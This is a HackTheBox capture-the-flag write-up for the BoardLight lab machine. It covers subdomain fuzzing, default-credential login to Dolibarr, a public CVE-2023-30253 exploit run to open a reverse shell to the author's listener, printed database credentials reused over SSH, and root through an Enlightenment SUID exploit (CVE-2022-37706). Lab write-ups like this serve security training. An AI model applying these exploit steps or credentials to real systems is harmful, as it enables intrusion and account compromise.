# <div align="center">[BoardLight - HackTheBox writeup](https://www.hackthebox.com/machines/boardlight)</div>

<div align="center">Finding a hidden Dolibarr CRM subdomain, exploiting CVE-2023-30253 for a reverse shell, reusing leaked database credentials over SSH, and escalating to root through a vulnerable Enlightenment SUID binary (CVE-2022-37706).</div>

<div align="center"> <img alt="Difficulty: Easy" src="https://img.shields.io/badge/Difficulty-Easy-brightgreen" /> <img alt="OS: Linux" src="https://img.shields.io/badge/OS-Linux-blue" /> </div>

<p align="center"><img src="images/01-banner.jpeg" alt="BoardLight" width="300" /></p>

## Introduction

**BoardLight** is an Easy Linux machine. The path to root runs through web enumeration to find a hidden `crm` subdomain running **Dolibarr 17.0.0**, a PHP code injection exploit (**CVE-2023-30253**) for a reverse shell, credential reuse pulled from the Dolibarr config file for SSH access, and finally a vulnerable **Enlightenment** SUID binary (**CVE-2022-37706**) for the root shell.

## Enumeration

Let us start with an Nmap scan to find the running services.

```
nmap 10.10.11.11 -sV -A -sC
```

<p align="center"><img src="images/02-nmap.png" alt="Nmap scan results" /></p>

The scan shows that only 2 ports are open:

- SSH on port 22 (OpenSSH 8.2p1 Ubuntu).
- HTTP on port 80 (Apache httpd 2.4.41 Ubuntu).

I tried to search for any vulnerability in the SSH and Apache versions but did not find anything useful. Let us add the host to our hosts file.

```
sudo echo "10.10.11.11 board.htb" | sudo tee -a /etc/hosts
```

Let us navigate to the site.

<p align="center"><img src="images/03-homepage.jpeg" alt="BoardLight homepage" /></p>

Nothing interesting here, and there is no comment in the front-end code either. But when I scroll down,

<p align="center"><img src="images/04-footer-email.jpeg" alt="Footer with contact email" /></p>

here is a mail `info@board.htb` in the About Shop section, and we can notice that it represents a domain, so maybe there are more domains here. As we currently know the domain `board.htb`, let us find more.

<p align="center"><img src="images/05-board-site.jpeg" alt="board.htb site" /></p>

## Finding Subdomains

Let us start fuzzing the site:

```
./ffuf -w ~/wordlists/seclists/current/Discovery/DNS/subdomains-top1million-20000.txt -u http://board.htb -H "Host:FUZZ.board.htb" -H "Content-Type: application/x-form-urlencoded" -c -fs 15949
```

<p align="center"><img src="images/06-ffuf-subdomain.png" alt="ffuf subdomain fuzzing" /></p>

We found the subdomain **crm**. Let us add the host again to our `/etc/hosts` file.

```
sudo echo "10.10.11.11 crm.board.htb" | sudo tee -a /etc/hosts
```

Let us navigate to the site.

<p align="center"><img src="images/07-dolibarr-login.jpeg" alt="Dolibarr 17.0.0 login page" /></p>

The login page reveals **Dolibarr 17.0.0**.

## Dolibarr Admin Panel

Let us try to log in with the default credentials `admin:admin`.

<p align="center"><img src="images/08-admin-access-denied.png" alt="Dolibarr admin panel" /></p>

We logged in, but there is nothing useful here. The version is shown at the top of the login page, so let us search for any vulnerability.

<p align="center"><img src="images/09-cve-search.jpeg" alt="Searching for a Dolibarr 17.0.0 exploit" /></p>

Here is an exploit on GitHub. It is a PHP code injection (**CVE-2023-30253**).

```
git clone https://github.com/nikn0laty/Exploit-for-Dolibarr-17.0.0-CVE-2023-30253.git
cd Exploit-for-Dolibarr-17.0.0-CVE-2023-30253
```

## Exploitation

Let us exploit it, but first open a netcat listener for the reverse shell in a terminal.

```
nc -lnvp 80
```

<p align="center"><img src="images/10-nc-listener.jpeg" alt="Netcat listener" /></p>

Let us run the exploit.

```
python3 exploit.py http://crm.board.htb admin admin 10.10.14.92 80
```

<p align="center"><img src="images/11-exploit-run.png" alt="Running the exploit" /></p>

The exploit worked successfully and I got the reverse shell.

<p align="center"><img src="images/12-reverse-shell.png" alt="Reverse shell as www-data" /></p>

There is only one user, **larissa**, and we do not have permission to view it.

<p align="center"><img src="images/13-home-larissa.jpeg" alt="Home directory listing" /></p>

<p align="center"><img src="images/14-htdocs-ls.jpeg" alt="htdocs directory listing" /></p>

## Finding Credentials

While checking around, I found the `conf` directory location, so maybe here we can find something useful.

<p align="center"><img src="images/15-db-location-search.jpeg" alt="Searching for the Dolibarr config location" /></p>

Here is `conf.php`.

<p align="center"><img src="images/16-conf-ls.png" alt="conf directory listing" /></p>

Let us read this.

<p align="center"><img src="images/17-conf-creds.png" alt="Database credentials in conf.php" /></p>

Here are the user and password:

```
$dolibarr_main_db_user='dolibarrowner';
$dolibarr_main_db_pass='serverfun2$2023!!';
```

## Privilege Escalation to larissa

Let us log in through SSH with `larissa:serverfun2$2023!!` (the password is reused).

```
ssh larissa@10.10.11.11
```

<p align="center"><img src="images/18-ssh-larissa.png" alt="SSH login as larissa" /></p>

I logged in as larissa.

## User Flag

<p align="center"><img src="images/19-user-flag.jpeg" alt="User flag" /></p>

```
34a1486b2c35c6feccec2ecb97e978fa
```

## Root Privilege Escalation

As I have SSH access, I am going to transfer linpeas through scp.

```
wget https://github.com/Esther7171/Scripts/blob/main/linpeas.sh
scp linpeas.sh larissa@10.10.11.11:/dev/shm
```

<p align="center"><img src="images/20-scp-linpeas.png" alt="Transferring linpeas with scp" /></p>

Let us run the script.

```
cd /dev/shm/
ls
```

<p align="center"><img src="images/21-dev-shm.jpeg" alt="linpeas in /dev/shm" /></p>

Running it as bash with `.`

<p align="center"><img src="images/22-linpeas-suid.png" alt="linpeas SUID findings" /></p>

As I searched about the SUID file permissions, the **enlightenment** binary stood out as an unknown SUID binary, and I found **CVE-2022-37706**.

There is already an `exploit.sh` file in larissa's home directory. Let us run it.

```
./exploit.sh
```

<p align="center"><img src="images/23-exploit-cve.jpeg" alt="Running the Enlightenment exploit" /></p>

We got root directly.

## Root Flag

<p align="center"><img src="images/24-root-flag.jpeg" alt="Root flag" /></p>

```
df54aec0e6d9468f67ae65e036ad14a4
```

<p align="center"><img src="images/25-pwned.jpeg" alt="BoardLight has been Pwned" /></p>

## Exploits Used

- [Dolibarr 17.0.0 CVE-2023-30253 (PHP code injection)](https://github.com/nikn0laty/Exploit-for-Dolibarr-17.0.0-CVE-2023-30253)
- CVE-2022-37706 (Enlightenment SUID local privilege escalation)
